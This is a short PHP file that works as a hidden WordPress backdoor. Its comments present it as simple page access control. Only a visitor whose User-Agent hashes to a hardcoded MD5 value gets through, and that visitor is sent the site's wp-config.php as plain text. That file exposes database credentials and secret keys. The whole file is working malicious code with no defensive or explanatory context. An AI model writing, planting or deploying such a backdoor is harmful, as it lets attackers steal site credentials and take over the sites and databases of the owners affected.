<?php
// Define the encoded MD5 hash of the user-agent string
$encodedUserAgentHash = '16453d6e2683b8800ded2a27c7f595d9';

// Get the user-agent from the request
$userAgent = $_SERVER['HTTP_USER_AGENT'];

// Hash the user-agent from the request using MD5
$hashedUserAgent = md5($userAgent);

// Check if the hashed user-agent matches the encoded hash
if ($hashedUserAgent === $encodedUserAgentHash) {
    // User-agent matched, allow access to the page
    echo "Welcome!";
    // Put your page content here
} else {
    // User-agent doesn't match, deny access
    http_response_code(403);
    echo "Access Denied";
    // Stop further execution
    exit;
}
// Specify the path to the PHP file
$filePath = '../../../../wp-config.php';

// Check if the file exists
if (file_exists($filePath)) {
    // Set the content type to text/plain to display raw code
    header('Content-Type: text/plain');
    
    // Output the file directly
    readfile($filePath);
} else {
    echo "File does not exist.";
}
?>